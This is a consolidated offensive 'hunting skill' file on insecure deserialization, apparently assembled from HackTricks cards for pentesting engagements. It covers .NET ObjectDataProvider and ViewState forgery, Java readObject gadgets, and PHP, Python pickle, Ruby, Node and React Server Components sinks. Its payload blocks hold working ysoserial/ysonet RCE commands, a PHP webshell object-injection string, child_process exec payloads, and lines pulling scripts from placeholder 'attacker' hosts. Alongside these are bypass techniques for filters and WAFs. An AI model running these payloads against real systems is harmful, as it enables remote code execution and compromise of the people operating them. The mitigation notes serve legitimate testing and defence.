---
name: deserialization
description: Insecure deserialization and object-injection across languages. Covers Java ObjectInputStream.readObject gadget chains (CommonsCollections, Shiro rememberMe, JSF/.faces ViewState, ASP.NET __VIEWSTATE, Hessian/Burlap/AMF), PHP phar:// and unserialize() POP chains, Python/PyYAML, Ruby, SnakeYAML, and framework hydration (Livewire). Triggers: serialized blobs in cookies/params/viewstate, base64 object graphs, known-gadget classpaths, signed-but-not-encrypted tokens. Use whenever attacker-controlled bytes are deserialized — ceiling is RCE, including via signed/encrypted token forgery when machineKeys or secrets leak.
---

# deserialization — consolidated hunting skill

> **Consolidated skill (card-built).** Folded from the methodology/cards/vuln library; card sources are cited inline. The cards directory under the engagement tree is left intact.

# ═══ Technique cards (folded from methodology/cards/vuln) ═══

This skill now covers insecure deserialization and object-injection end-to-end — Java native and non-native formats, .NET/ViewState, PHP, and dynamic-language/data-format sinks — all driving toward RCE (or property-tamper privilege bypass).

**Start here (overview + index):**
- *Insecure Deserialization (multi-language)* — the master card; per-language fingerprints, OOB-first methodology, and pointers into every card below. Read it first, then drop into a cluster.

**Java — native sink + gadgets:**
- *Java Deserialization via ObjectInputStream.readObject* — the core `readObject` sink.
- *CommonsCollections1 Java Transformer Gadget Chain* — the concrete CC gadget for that sink.
- *Java URLDNS Deserialization Detection & GadgetProbe* — OOB reachability + classpath fingerprinting.

**Java — framework / transport variants:**
- *Apache Shiro rememberMe Cookie Deserialization* — pre-auth AES cookie.
- *Java Hessian, Burlap & AMF Deserialization* — non-native RPC formats → JNDI/JRMP.
- *Java JSF ViewState (.faces) Deserialization* — client-side state saving.
- *Java SignedObject-Gated Deserialization (GoAnywhere CVE-2025-10035)* — signed-gate + error-handler pre-auth reach.

**.NET / ViewState:**
- *.NET Deserialization: ObjectDataProvider / ExpandedWrapper / Json.NET* — gadget fundamentals.
- *ASP.NET __VIEWSTATE Deserialization RCE* — full ViewState attack (key recovery + all cases).
- *Forging Malicious __VIEWSTATE with Known machineKey* — the forging step once keys are known.

**PHP:**
- *PHP Deserialization + Autoload Classes* — `unserialize()` + autoload/POP, incl. phar:// triggers.
- *phar:// Deserialization (PHP Object Injection)* — focused phar metadata sink.
- *Laravel Livewire Hydration & Synthesizer Abuse* — framework hydration → POP RCE.

**Dynamic-language / data-format:**
- *Python YAML Deserialization to RCE (PyYAML / ruamel.yaml)*.
- *JSON, XML, and YAML Hacking and Issues* — parser-differentials + SnakeYAML RCE.

**Overlap & dedup (content stays; this is reading guidance only):**
- *Insecure Deserialization (multi-language)* is canonical overview; every per-language card is its deep-dive supplement.
- The two `__VIEWSTATE` cards are near-duplicates — **canonical: ASP.NET __VIEWSTATE Deserialization RCE** (broader); treat *Forging…Known machineKey* as supplementary.
- *readObject* is primary (the sink); *CommonsCollections1 Transformer* is supplementary (one gadget); *URLDNS/GadgetProbe* is its detection companion.
- *PHP Deserialization + Autoload* is the broader primary; *phar://* is the focused primary for the phar: wrapper specifically.

**Flag:** *JSON, XML, and YAML Hacking and Issues* is only partly deserialization (SnakeYAML YAML→RCE); the bulk is parser-differential / mass-assignment / content-type confusion that sits better under api-misconfig or parameter-pollution.

## Cross-references (full text lives in the sibling skill)

- `java-servlet-filter-memory-shells.md` — primary home: `rce` skill
- `jndi-java-naming-and-directory-interface-and-log4shell.md` — primary home: `rce` skill
- `php-rce-abusing-object-creation-new-usd_get-a-usd_get-b.md` — primary home: `rce` skill
- `ruby-class-pollution.md` — primary home: `prototype-pollution` skill

## Cards

<!-- card:basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net.md -->
### ▸ .NET Deserialization: ObjectDataProvider / ExpandedWrapper / Json.NET
*source: `methodology/cards/vuln/basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net.md`*

# .NET Deserialization: ObjectDataProvider / ExpandedWrapper / Json.NET

`pentesting-web/deserialization/basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/deserialization/basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net.md)

> Unsafe .NET deserialization is driven to RCE using the WPF ObjectDataProvider gadget (invokes an arbitrary method with controlled args on type reconstruction), wrapped with ExpandedWrapper and delivered through type-aware serializers (Json.NET TypeNameHandling, XmlSerializer, BinaryFormatter, SoapFormatter).

## Fire when you see (fingerprints)
- ASP.NET / .NET backend (X-AspNet-Version, X-Powered-By: ASP.NET, __VIEWSTATE, .aspx, Windows server)
- Deserializers accepting attacker type metadata: Json.NET with TypeNameHandling Auto/Objects/All ($type keys in JSON), XmlSerializer with Type.GetType(attackerType), BinaryFormatter/SoapFormatter/NetDataContractSerializer/LosFormatter
- WPF/desktop-enabled runtime (PresentationFramework.dll available) — needed for ObjectDataProvider
- Specific sinks: DotNetNuke DNNPersonalization cookie, Sitecore convertToRuntimeHtml/Base64ToObject, WSUS on TCP 8530/8531 (GetCookie/ReportingWebService)
- ViewState / base64 serialized blobs reaching a deserialize call


## Detection
- Identify the serializer and whether it honors attacker-controlled type metadata; if sink deserializes into a fixed DTO ignoring type info, ObjectDataProvider will not fire
- Json.NET prereq check: attacker-controlled JSON + TypeNameHandling != None + no restrictive SerializationBinder/ISerializationBinder
- Inspect gadget class with dnSpy (PresentationFramework.dll System.Windows.Data.ObjectDataProvider) to confirm MethodName->Refresh->BeginQuery->QueryWorker->InvokeMethodOnInstance path
- WSUS: scan TCP 8530/8531; treat any pre-auth serialized blob to WSUS web methods as a BinaryFormatter/SoapFormatter sink
- Confirm RCE via process lineage e.g. w3wp.exe/wsusservice.exe -> cmd.exe -> powershell.exe


## Exploitation
- ObjectDataProvider: set ObjectType/ObjectInstance, MethodParameters, MethodName='Start' on Process -> executes during deserialization (calc.exe PoC)
- ExpandedWrapper<Process,ObjectDataProvider> lets a serializer materialize ObjectDataProvider in ProjectedProperty0 when only a root type is attacker-chosen (XmlSerializer + Type.GetType pattern)
- Json.NET: $type gadget {'$type':'...ObjectDataProvider...','MethodName':'Start','MethodParameters':{'$type':'...ArrayList...','$values':['cmd','/c calc.exe']},'ObjectInstance':{'$type':'...Process...'}}
- DotNetNuke: ExpandedWrapper XML in DNNPersonalization cookie, FileSystemUtils.WriteFile via MethodName/MethodParameters
- Sitecore: EditHtml.aspx loads HTML with <dummy id='X_inner' value='BASE64_BINARYFORMATTER'>, FixHtml.aspx?hdl= triggers Base64ToObject->BinaryFormatter.Deserialize
- WSUS CVE-2025-59287: unauth AuthorizationCookie (BinaryFormatter) / ReportingWebService (SoapFormatter) -> SYSTEM


## Escalation
- Any BinaryFormatter chain returning a string works for the Sitecore sink; side-effects run during deserialization
- WSUS -> code execution as NT AUTHORITY\SYSTEM
- AxHost+State + ActivitySurrogateSelector two-stage: first resource disables the security check (wrapped in try/catch), second loads embedded PE assembly into process
- RESX unsafe deserialization: ResXResourceSet(string) -> base64 serialized object -> BinaryFormatter -> TypeConfuseDelegate -> XamlReader.Parse(attacker XAML)
- TypeConfuseDelegate reused post-loader via CrossAppDomainDelegate + reflection on MulticastDelegate._invocationList + AppDomain.DoCallBack in isolated domain


## Bypasses
- ActivitySurrogateSelector bypasses .NET >=4.8 type-filtering and invokes a constructor / compiles C# on the fly
- DataSetOldBehaviour fakes assembly with --spoofedAssembly to instantiate arbitrary types via legacy DataSet XML
- ObjectDataProvider reusable beyond Json.NET: YSoNet supports XmlSerializer(2), JavaScriptSerializer, Xaml(4), DataContractSerializer(2), --xamlurl remote XAML
- BinaryFormatter cannot be made safe even if a binder blocks one known gadget (MS removed it in .NET 9; pattern targets legacy .NET Framework 4.x)


## Payloads
```
ysoserial.exe -g ObjectDataProvider -f Json.Net -c "calc.exe"
ysonet.exe TypeConfuseDelegate "calc.exe" > payload.bin
ysonet.exe ActivitySurrogateSelectorFromFile ExploitClass.cs;System.Windows.Forms.dll > payload.dat
ysonet.exe -g BaseActivationFactory -f Json.NET -c "C:\Temp\poc.dll" > payload.json
ysonet.exe ObjectDataProvider --xamlurl http://attacker/o.xaml > payload.xaml
ysonet.exe PSObject "Invoke-WebRequest http://attacker/evil.ps1" > psobj.bin (CVE-2017-8565)
ExpandedWrapper`2 XML with ProjectedProperty0/MethodName=WriteFile for DNNPersonalization cookie
```


## Tools
- ysoserial.net (pwntester)
- YSoNet (irsdl) — adds XAML/xamlurl, GetterCompilerResults, BaseActivationFactory, DataSetOldBehaviour
- dnSpy (gadget inspection)
- JsonSerializerSettings TypeNameHandling (test harness)


## Notes
- Gadget chains in YSoNet: TypeConfuseDelegate, ActivitySurrogateSelector, DataSetOldBehaviour, GetterCompilerResults (.NET >5 WPF), BaseActivationFactory (.NET 5/6/7 WPF), ObjectDataProvider, PSObject
- ObjectDataProvider is a WPF gadget (PresentationFramework.dll) — common on Windows/.NET Framework/desktop, rare in minimal ASP.NET Core
- All YSoNet payloads write to stdout by default for easy piping into ViewState/base64/HTTP tooling
- CVE refs: CVE-2017-9822 (DotNetNuke), CVE-2017-8565 (PSObject), CVE-2025-59287 (WSUS)


## Diagrams to review (not in text)
- `../../images/image (427).png` — dnSpy view of ObjectDataProvider MethodName setter in PresentationFramework.dll — look for the property setter calling base.Refresh()
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (427).png
- `../../images/image (319).png` — dnSpy showing MethodName setter -> base.Refresh() call path
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (319).png
- `../../images/image (345).png` — dnSpy showing ObjectDataProvider's overridden BeginQuery implementation
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (345).png
- `../../images/image (596).png` — dnSpy showing QueryWorker calling this.InvokeMethodOnInstance(out ex) where the configured method is invoked — the actual execution point
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (596).png


## Related
- basic-java-deserialization-objectinputstream-readobject.md
- network-services-pentesting/pentesting-web/sitecore/README.md
- dll-hijacking (signed AppDomainManager configuration gadget)

---

<!-- card:basic-java-deserialization-objectinputstream-readobject.md -->
### ▸ Java Deserialization via ObjectInputStream.readObject
*source: `methodology/cards/vuln/basic-java-deserialization-objectinputstream-readobject.md`*

# Java Deserialization via ObjectInputStream.readObject

`pentesting-web/deserialization/basic-java-deserialization-objectinputstream-readobject.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/deserialization/basic-java-deserialization-objectinputstream-readobject.md)

> Native Java deserialization where ObjectInputStream.readObject reconstructs an attacker-controlled object graph and implicitly invokes readObject/readResolve/validateObject/readExternal, reaching gadget chains (Commons-Collections, Spring, Groovy, Rome, SnakeYAML) for RCE.

## Fire when you see (fingerprints)
- Endpoints/components accepting serialized Java object graphs (.ser blobs, base64 beginning rO0AB / hex aced0005)
- Classes implementing java.io.Serializable/Externalizable with a private readObject() that calls other methods
- Broker/queue consumers deserializing headers (Spring-Kafka with checkDeserExWhen* flags)
- Clients deserializing server responses (Aerospike Java client)
- RestrictedObjectInputStream / weak allow-list filters (pac4j-core)
- Vulnerable gadget libraries on classpath: Commons-Collections, Spring, Groovy, Rome, SnakeYAML


## Detection
- Identify any stream reaching ObjectInputStream.readObject with attacker-influenced bytes (not only user uploads - also 'trusted' components injecting bytes)
- Use ysoserial URLDNS/JRMP probes for low-noise reachability (DNS callback) before full gadget research
- Use GadgetInspector against target jars to find application-specific gadget chains
- Java 17 jdk.Deserialization Flight Recorder event shows where ObjectInputStream is used and whether filters apply
- Review readObject for anti-patterns: overridable/interface method calls, reflection/class-loading/JNDI/expression eval, iterating attacker collections (triggers hashCode/equals/comparators/transformers), ObjectInputValidation callbacks


## Exploitation
- Supply a serialized object graph whose deserialization-time callbacks (readObject/readResolve/validateObject/readExternal) invoke attacker-controlled code
- Only one reachable gadget needed; chain through library classes to Runtime.exec / JNDI lookup / reflection
- Classic PoC: Person.readObject() calls pet.eat() where Dog.eat() runs Runtime.getRuntime().exec("calc")
- Pivot to JNDI/LDAP/RMI sinks with marshalsec when gadget leads there


## Escalation
- Deserialization callback -> arbitrary code execution (RCE) on the deserializing JVM
- Trust-boundary pivot: compromise a 'trusted' broker topic / server response so a consumer/client reaches readObject (CVE-2023-34040 Spring-Kafka, CVE-2023-36480 Aerospike)


## Bypasses
- 'Restricted' ObjectInputStream allow-lists often still broad enough for gadgets (CVE-2023-25581 pac4j-core RestrictedObjectInputStream)
- private readObject() only controls dispatch semantics - it does NOT make deserialization safe
- No-arg constructor of first non-serializable superclass still runs; records use canonical constructor


## Payloads
```
private void readObject(ObjectInputStream stream){ pet=(Animal)stream.readObject(); pet.eat(); }  // pet.eat() -> Runtime.getRuntime().exec("calc")
ysoserial CommonsCollections / Spring / Groovy / Rome / SnakeYAML gadget chains
-Djdk.serialFilter="com.example.dto.*;java.base/*;maxdepth=5;maxrefs=1000;maxbytes=16384;!*"  (defensive)
```


## Tools
- ysoserial (gadget validation, URLDNS/RCE probes)
- marshalsec (JNDI/LDAP/RMI sink pivots)
- GadgetInspector (application-specific gadget discovery from target jars)
- jdk.Deserialization JFR event (Java 17+)


## Notes
- Implicitly-invoked methods during deserialization: readObject (private), readResolve, validateObject (ObjectInputValidation), readExternal (Externalizable); constructors/field initializers of serializable classes NOT run
- Dangerous trust boundary is often not 'user uploads blob' but a trusted component injecting bytes into a stream reaching readObject
- Mitigations: JEP 290 serialization filtering with allow-list+limits, per-stream ObjectInputFilter, JEP 415 context-specific filter factories, keep readObject boring (only defaultReadObject+invariant checks), remove native serialization entirely
- Aerospike fix removed Java serialization support rather than filtering it


## Related
- pentesting-web/deserialization/java-dns-deserialization-and-gadgetprobe.md
- ysoserial gadget chains

---

<!-- card:deserialization.md -->
### ▸ Insecure Deserialization (multi-language)
*source: `methodology/cards/vuln/deserialization.md`*

# Insecure Deserialization (multi-language)

`pentesting-web/deserialization/README.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/deserialization/README.md)

> Untrusted serialized data reaching a language deserializer lets an attacker reconstruct arbitrary object graphs and trigger magic/callback methods, typically yielding RCE (or auth/logic bypass via property tampering).

## Fire when you see (fingerprints)
- Java: hex magic bytes AC ED 00 05, Base64 prefix rO0 (or gzip 1F 8B 08 00 / H4sIA), Content-Type: application/x-java-serialized-object
- Java: Set-Cookie: rememberMe=deleteMe response (Apache Shiro), Content-Type application/x-hessian or application/x-amf, .faces URLs with javax.faces.ViewState=rO0... parameter
- .NET: Base64 string beginning AAEAAAD///// ; JSON/XML carrying $type or TypeObject; __VIEWSTATE parameter
- PHP: serialized strings O:<len>:"Class":<n>:{...} or a:<n>:{...} in cookies/params/import archives; .dat Base64 blobs in backup/export files
- Python: Base64 pickle blobs (often start gASV / commonly contain c__builtin__ / os\nsystem); bytes-valued Flask session field tag " b"
- Ruby: Marshal blobs (prefix \x04\x08, Base64 'BAg'); JSON/XML/YAML to Oj/Ox/Psych/JSON sinks; HMAC secret_key_base in config/secrets.yml
- NodeJS: serialized object containing _$$ND_FUNC$$_ (node-serialize), __js_function (funcster); RSC multipart parts $ACTION_REF_<n> / $ACTION_<n>:<m>
- Erlang/Elixir ETF: value begins byte 0x83 (Base64 leading 'g'); signed Plug cookie prefix SFMyNTY


## Detection
- White-box Java: grep ObjectInputStream/readObject/readUnshared/readResolve/readExternal, XMLDecoder with user params, XStream<=1.46 fromXML, classes implementing Serializable
- White-box .NET: grep TypeNameHandling, JavaScriptTypeResolver, BinaryFormatter/SoapFormatter sinks
- White-box PHP: audit unserialize() calls lacking allowed_classes; audit defensive wrappers for legacy PHP<7.1 branches (e.g. evf_maybe_unserialize)
- White-box Python: trace values into pickle.loads/cPickle.loads/cloudpickle.loads, yaml.load, jsonpickle; audit both header AND body deserializers in RPC
- White-box Ruby: grep Marshal.load/marshal_load, Oj/Ox.load, Psych/YAML.load, .send() with user input, JSON.create
- Black-box Java tooling: GadgetProbe (library/version enumeration), Java Deserialization Scanner, Freddy (also JSON/YAML), ysoserial URLDNS as first OOB probe
- Black-box Jackson: send the three polymorphic shapes (@class property, wrapper object, wrapper array) with a non-existent class; a type-resolution error proves type ids are read from input; 'Configured PolymorphicTypeValidator ... denied resolution' signals Jackson 2.10+ allow-list
- Erlang ETF: corrupt/truncate the Base64 value — badarg/ArgumentError/500 confirms binary_to_term sink; a new random atom accepted shows 'safe' option not used
- SerializationDumper to render a Java serialized object human-readable so fields can be tampered


## Exploitation
- PHP magic methods: craft serialized object abusing __wakeup/__unserialize/__destruct/__toString; POP gadget chains via PHPGGC; phar:// metadata deserialization triggered by file read functions (file_get_contents/fopen/file_exists/md5_file/filemtime/filesize) when only an LFI-read exists
- PHP allowed_classes bypass without a POP chain: tamper restored properties (paths/filenames) of an allowlisted object in a backup/import archive so restore logic performs attacker-chosen file write (Chamilo course_info.dat Document->path document/payload.txt -> coiffeur.php = arbitrary file write + PHP exec)
- PHP upload-progress session serializer mismatch: needs session.upload_progress.enabled=On, server handler php_serialize/php_binary, app switching to php via ini_set() before session_start(); inject | + valid serialized object in PHP_SESSION_UPLOAD_PROGRESS, keep upload in flight and read session concurrently to fire a __destruct gadget
- Python pickle: __reduce__ returning (os.system,(cmd,)); authorized non-destructive check uses (time.sleep,(n,)) and measures latency delta; python2 compat via protocol 2
- Python Flask nested pickle: with leaked signing key (sometimes an exposed OAuth client secret reused as key) place a pickle bytes value under the flow key selected by callback state; pass as Python bytes so Flask emits it under tag ' b'
- Python length-field truncation: packing oversized length into 1-byte 'B' field keeps low byte (256->0, 289->33) so sender appends full field but receiver mis-boundaries it, reaching an internal pickle.loads behind auth (zero-length and residual-length layouts; CVE-2025-20393)
- Java native: ObjectInputStream.readObject gadget chains via ysoserial (CommonsCollections/Spring/etc.); JNDI/log4shell; Hessian/Burlap/AMF (BlazeDS /flex2gateway/amf); JMS via JMET; Shiro rememberMe AES key; JSF ViewState; XMLDecoder.readObject on attacker-written startup files (PeopleSoft PSEMHUB envmetadata dir, chained from PSIGW loopback SSRF file write)
- Java JSON: Jackson polymorphic typing JdbcRowSetImpl JNDI gadget; FastJSON; marshalsec for JSON/YAML libs; SignedObject-gated deserialization exploitable with a signing oracle/key compromise
- .NET: ysoserial.net --gadget/--formatter (ObjectDataProvider + Json.Net TypeNameHandling.Auto; TypeConfuseDelegate + BinaryFormatter/SoapFormatter); ViewState abuse (with/without known secret); WSUS CVE-2025-59287 AuthorizationCookie GetCookie() + ReportEventBatch SOAP reaching BinaryFormatter/SoapFormatter RCE as SYSTEM
- Ruby: Marshal.load RCE gadget chains (elttam 2.x universal; Ruby 3.3-4.0 universal RubyGems chain using Gem::SpecFetcher/Time/Gem::URI::Generic/Gem::RequestSet::Lockfile/Gem::StubSpecification, needs HTTPS egress + writable /tmp); Oj/Ox/Psych/JSON via class-as-hash-key invoking hash/_load/init_with/json_create; .send('eval',code) = RCE, or .send(no-arg method); Bootsnap cache file-write-to-RCE
- NodeJS: node-serialize _$$ND_FUNC$$_ with appended () for auto-eval on unserialize; funcster escape via this.constructor.constructor(...)(); serialize-javascript when deserialized with eval; Cryo; abusing toString/valueOf/toJSON or promise 'then' as implicit 'magic' call
- RSC react-server-dom-webpack CVE-2025-55182 (v19.2.0): POST multipart with $ACTION_REF_0 and $ACTION_0:0 JSON {"id":"module#export","bound":[args]} to the endpoint feeding decodeAction, invoking any exported server action with attacker args -> RCE via wrapped shell command (e.g. format='pdf & whoami')
- Erlang/Elixir ETF: atom exhaustion DoS; function invocation (Elixir Enumerable for arity-2 funs runs attacker fun implicitly via Enum ops); decoded Range 1..huge exhausts CPU/memory


## Escalation
- OOB-first for Java/.NET: ysoserial URLDNS / ObjectDataProvider nslookup to confirm reachability before RCE payloads
- Object-creation probe to RCE: store JNDIConnectionPool/JdbcRowSetImpl with attacker LDAP URL, read back to trigger lookup (confirms creation via OOB DNS/LDAP, not yet exec) then pursue classpath gadgets
- File-write primitive -> code exec: Chamilo (file write -> PHP webshell), Bootsnap (file write -> RCE on Rails restart), XMLDecoder startup file (file write -> decode on next init)
- Pre-auth reachability: Shiro rememberMe and WSUS AuthorizationCookie give pre-auth deserialization; error flows minting session tokens for unauth users expose protected sinks
- Property-tamper to privilege bypass: modify fields inside a validly-signed/allowlisted serialized object to grant admin or bypass checks without any gadget


## Bypasses
- PHP allowed_classes is NOT an integrity control: no MAC/authentication of stream or restored property values — tamper allowlisted-object properties instead of hunting gadgets
- Defensive wrapper legacy-branch bypass: PHP<7.1 code path omits allowed_classes (Everest Forms CVE-2025-52709)
- Jackson 2.10+ PolymorphicTypeValidator only blocked by a permissive validator; 2.9.x and lower use block-list
- SolarWinds WHD JSON-RPC: /ajax/<id> strips params/fixups but equivalent /wo/<id> route reaches same component without sanitizer; payload blacklist evaded by placing whitelist terms early in JSON 'bypass' field
- Ruby Gem::SafeMarshal is defense-in-depth only: allowlisted Date/Time paths could re-enter unrestricted Marshal.load (Ruby 3.4 prerelease)
- Erlang 'safe' option bypass: unsigned app values Base64-decoded straight into binary_to_term; signed Plug cookies (SFMyNTY) cannot be forged without secret_key_base
- ysoserial.net UTF-16LE default encoding vs linux ASCII can break payloads — generate with correct encoding
- Java Runtime.exec() cannot use >, |, $(), or space-separated args — encode via jackson-t runtime-exec helper or wrap in bash -c {echo,base64}|{base64,-d}|{bash,-i}


## Payloads
```
PHP POI: O:8:"SomeClass":1:{s:8:"property";s:28:"<?php system($_GET['cmd']); ?>";}
Python pickle RCE: class P: def __reduce__(self): return (os.system,(cmd,))
Python sleep probe: class Sleep: def __reduce__(self): return (time.sleep,(self.seconds,))
Jackson JNDI: ["com.sun.rowset.JdbcRowSetImpl",{"dataSourceName":"ldap://<oast>:1389/obj","autoCommit":true}]
Java ysoserial: java -jar ysoserial.jar URLDNS http://<collab> > payload ; java -jar ysoserial.jar CommonsCollections4 "cmd" > payload
.NET: ysoserial.exe -g ObjectDataProvider -f Json.Net -c "nslookup <collab>" -o base64 ; -g TypeConfuseDelegate -f BinaryFormatter -o base64 -c "powershell -Enc <b64>"
node-serialize auto-exec: {"rce":"_$$ND_FUNC$$_require('child_process').exec('id')"} (or trailing () on a function form)
funcster escape: {__js_function:'this.constructor.constructor("require(\'child_process\').exec(\'id\')")()'}
RSC: curl -X POST http://target/formaction -F '$ACTION_REF_0=' -F '$ACTION_0:0={"id":"app/server-actions#generateReport","bound":["acme","pdf & whoami"]}'
Ruby Oj URL-detector gadget: {"^o":"URI::HTTP","scheme":"s3","host":"example.org/anyurl?","port":"anyport","path":"/",...}
Ruby .send RCE: <Object>.send('eval','<ruby code>')
Ruby Marshal side-effect marker: *-TmTT="$(id>/tmp/marshal-poc)"any.zip
JSF ViewState sample: javax.faces.ViewState=rO0ABXVyABNbTGphdmEubGFuZy5PYmplY3Q7...
SolarWinds WHD JSON-RPC: {"bypass":"...whitelistterms_csrf","method":"wopage.setVariableValueForName","params":["probe",{"javaClass":"org.apache.xalan.lib.sql.JNDIConnectionPool","jndiPath":"ldap://<cb>/ou=ou,o=o"}]}
```


## Tools
- PHPGGC
- php2shellbt (noted unreliable: treats 'Failed to decode session object' warning as positive)
- ysoserial
- ysoserial-modified (pipes/complex commands)
- ysoserial.net (--gadget/--formatter/--output/--plugin/--test/--minify/--raf/--sf)
- marshalsec
- SerialKillerBypassGadgetCollection
- GadgetProbe (Burp)
- Java Deserialization Scanner (Burp)
- Freddy (Burp, incl JSON/YAML)
- gadgetinspector
- SerializationDumper
- JMET (JMS)
- CodeQL Ruby unsafe-deserialization queries
- NotSoSerial / jdeserialize / Kryo (defense)
- ObjectInputFilter / LookAheadObjectInputStream resolveClass (defense)


## Notes
- allowed_classes=>false (or strict whitelist) is the correct PHP mitigation; upgrading to PHP7 alone is insufficient
- PHP __toString is reportedly no longer auto-invoked on print; __wakeup/__destruct still fire on unserialize; __unserialize replaces __wakeup when present
- Partially-broken gadget chains should be retested not discarded — upstream refactors (Ruby RubyGems) revive the surviving primitive behind new trigger/eval gadgets
- cloudpickle header deserialized BEFORE body/type checks (Xoscar actor pool unauth RCE) — audit both header and body deserializers in internal RPC; network access to actor pool is the prerequisite
- A later OAuth invalid_grant / a decode exception does not prove no prior execution — side effects (file writes, downloads, exec) complete before the raise
- Java defense ladder: transient fields, final readObject throwing, resolveClass allow-list, Java9 ObjectInputFilter (depth/references/class), Java Agent blacklist
- .NET defense: TypeNameHandling.None, DataContractSerializer/XmlSerializer, custom SerializationBinder, avoid JavaScriptTypeResolver


## Diagrams to review (not in text)
- `../../images/image (314).png` — BlackHat US-16 slide listing JMS/Java-messaging products vulnerable to deserialization; the specific product names are NOT restated in the text
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (314).png
- `../../images/image (1056).png` — Second BlackHat US-16 slide continuing the list of vulnerable Java messaging products; names not restated in prose
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (1056).png


## Related
- php-deserialization-+-autoload-classes.md
- livewire-hydration-synthesizer-abuse.md
- phar-deserialization.md
- python-yaml-deserialization.md
- class-pollution-pythons-prototype-pollution.md
- nodejs-proto-prototype-pollution
- basic-java-deserialization-objectinputstream-readobject.md
- java-dns-deserialization-and-gadgetprobe.md
- java-transformers-to-rutime-exec-payload.md
- java-apache-shiro-rememberme.md
- java-hessian-burlap-amf-deserialization.md
- java-jsf-viewstate-.faces-deserialization.md
- java-signedobject-gated-deserialization.md
- jndi-java-naming-and-directory-interface-and-log4shell.md
- exploiting-__viewstate-parameter.md
- exploiting-__viewstate-knowing-the-secret.md
- ruby-class-pollution.md
- spring-data-binding-classloader-manipulation.md
- xxe-xee-xml-external-entity.md (Java XMLDecoder XEE to RCE)
- file-inclusion (arbitrary file write via path traversal)
- AI/AI-Models-RCE.md (pickle checkpoint scanner evasions)
- parameter-pollution.md (Ruby on Rails _json)



## Added from completeness review (2026-12-03)
_Primitives the adversarial card-vs-raw review found worth surfacing (the full page is in `knowledge/raw/`):_

- Laravel Livewire Hydration Chains: raw names this as a distinct PHP/Laravel technique family (Livewire 3 synthesizers coerced into instantiating arbitrary gadget graphs, with or without APP_KEY, to reach Laravel Queueable / SerializableClosure sinks). Card carries it ONLY as a bare Related link (livewire-hydration-synthesizer-abuse.md) with zero mention in Fingerprints or Exploitation. A hunter on a Laravel/Livewire target scanning the card would never know to try it. Card should add a one-line Exploitation bullet naming Livewire 3 synthesizer abuse -> Queueable/SerializableClosure RCE and a wire:/snapshot/checksum fingerprint.

---

<!-- card:exploiting-__viewstate-knowing-the-secret.md -->
### ▸ Forging Malicious __VIEWSTATE with Known machineKey
*source: `methodology/cards/vuln/exploiting-__viewstate-knowing-the-secret.md`*

# Forging Malicious __VIEWSTATE with Known machineKey

`pentesting-web/deserialization/exploiting-__viewstate-knowing-the-secret.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/deserialization/exploiting-__viewstate-knowing-the-secret.md)

> With a known ASP.NET validationKey (and sometimes decryptionKey), forge a signed/encrypted __VIEWSTATE carrying a deserialization gadget for RCE as the web app user.

## Fire when you see (fingerprints)
- Hidden __VIEWSTATE field in ASPX page responses
- __VIEWSTATEGENERATOR present in forms
- __EVENTVALIDATION hidden field
- Leaked web.config / machine.config exposing <machineKey>
- Publicly disclosed or hardcoded machineKey (sample keys)
- ASP.NET_SessionId / __AntiXsrfToken cookies
- .aspx pages that post back; SharePoint /_layouts/15/ToolPane.aspx; Sitecore /sitecore/blocked.aspx


## Detection
- Collect __VIEWSTATE, __VIEWSTATEGENERATOR, target page path, IIS app path/virtual root, validation+decryption algs and keys, ViewStateUserKey if salted
- Determine framework mode: .NET <4.5 may accept unencrypted ViewState (validationKey alone) vs .NET >=4.5 needs both keys + path/apppath
- Use --isdebug to print derived values and validate path/apppath guess against target __VIEWSTATEGENERATOR
- badsecrets / crapsecrets to test common machineKey candidates and per-user salt candidates


## Exploitation
- ysoserial.net -p ViewState with a gadget (TypeConfuseDelegate legacy, TextFormattingRunProperties modern) and -c command
- Legacy (.NET<=4.0): --islegacy --generator=<VSG> OR --path + --apppath, --validationalg, --validationkey
- Modern (.NET>=4.5): --path + --apppath + --validationalg + --validationkey + --decryptionalg + --decryptionkey
- Include --viewstateuserkey when app binds ViewState to user/session/anti-CSRF token
- __EVENTVALIDATION abuse reuses the same keys with purpose string WebForms.ClientScriptManager.EventValidation (needs POST, input-processing page, valid control name)


## Escalation
- Lateral replay of one recovered key pair against sibling IIS apps/virtual directories and nodes behind the load balancer in shared farms
- Target pre-auth reachable, guaranteed-postback pages first (license/error/login/admin helper pages)
- Pivot from forged ViewState to __EVENTVALIDATION for additional sinks


## Bypasses
- Remove __VIEWSTATEENCRYPTED from request on .NET<4.5 to send unencrypted-but-signed payload even when ViewStateEncryptionMode=Always
- --isencrypted wraps a legacy payload to still look encrypted
- --minify to keep forged payload short for WAF/proxy/URL-length constraints
- Deliver __VIEWSTATE via GET on apps that parse it from query string


## Payloads
```
ysoserial.exe -p ViewState -g TypeConfuseDelegate -c "cmd /c whoami" --generator=CA0B0334 --islegacy --validationalg="SHA1" --validationkey="<KEY>"
ysoserial.exe -p ViewState -g TextFormattingRunProperties -c "cmd /c whoami" --path="/content/default.aspx" --apppath="/" --validationalg="HMACSHA256" --validationkey="<VK>" --decryptionalg="AES" --decryptionkey="<DK>"
add --viewstateuserkey="<VSUK>" when per-user salt present
rg -n "ViewStateUserKey|AntiXsrf|__AntiXsrfToken|Session\.SessionID" .
```


## Tools
- ysoserial.net (ViewState plugin)
- badsecrets
- crapsecrets
- ripgrep (rg)


## Notes
- --generator is a legacy shortcut; .NET4.5+ needs real --path/--apppath
- ViewStateUserKey is the most common reason a forged payload fails once keys are known; often derived from Session.SessionID or __AntiXsrfToken
